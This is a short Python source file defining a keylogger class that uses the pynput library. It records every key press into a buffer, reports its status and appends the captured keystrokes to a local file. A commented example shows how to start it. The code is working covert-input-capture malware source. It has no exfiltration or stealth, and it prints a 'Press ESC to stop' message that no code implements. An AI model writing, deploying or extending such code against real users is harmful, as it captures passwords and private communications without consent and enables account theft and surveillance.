class Keylogger:
    """Keylogger class to monitor and log keyboard events."""

    def __init__(self):
        """Initialize the keylogger."""
        from pynput import keyboard
        self.log_buffer = []
        self.listener = keyboard.Listener(on_press=self.on_key_press)

    def on_key_press(self, key):
        """Callback function to handle key press events."""
        try:
            self.log_buffer.append(key.char)
        except AttributeError:
            # Handle special keys
            self.log_buffer.append(str(key))

    def start(self):
        """Start the keylogger."""
        self.listener.start()
        print("Keylogger started. Press ESC to stop.")

    def stop(self):
        """Stop the keylogger."""
        self.listener.stop()
        print("Keylogger stopped.")

    def get_status(self):
        """Return the status of the keylogger."""
        return {
            'is_running': self.listener.running,
            'log_buffer': self.log_buffer
        }

    def save_log(self, file_path):
        """Save the logged keystrokes to a file."""
        with open(file_path, 'a') as log_file:
            log_file.write(''.join(self.log_buffer) + '\n')
        self.log_buffer.clear()  # Clear the buffer after saving

# Example usage:
# if __name__ == "__main__":
#     logger = Keylogger()
#     logger.start()
#     # Add logic to stop the logger and save logs as needed.